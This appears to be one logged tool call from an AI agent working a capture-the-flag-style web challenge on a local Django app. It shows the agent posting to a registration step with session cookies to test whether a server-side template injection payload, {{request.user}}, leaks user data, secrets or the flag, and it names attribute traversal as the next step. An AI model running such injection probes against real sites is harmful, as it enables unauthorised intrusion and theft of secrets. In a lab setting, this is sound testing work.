# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 提交step2并跟随重定向到step3读取{{request.user}}回显结果

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 读取step3中request.user的渲染结果，判断是否泄露用户信息或flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=hRQuFC4SUK7qGcr8PlefgjE6Zb64KO3S; sessionid=nbh5ckz8dmf2e65y26f9waqkbrn5grni","keyword":"alert","method":"POST","post-params":"csrfmiddlewaretoken=gh2XYkL46w2bmMduuwwm94Ma7IRpW972nYIhtMFMQ6ZrSOus9HArfdg6WJNjwN0K\u0026email=user_test@test.com","redirect-times":1,"regexp-match":"AnonymousUser|user|flag\\{|admin|root|SECRET|QueryDict|SessionStore|WSGIRequest|alert","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32790/accounts/register/step2/"},"human_readable_thought":"提交step2并跟随重定向到step3读取{{request.user}}回显结果","identifier":"ssti_request_user_step3_check","next_movements":[{"id":"ssti_safe_attr_traverse","op":"doing"}]}
```

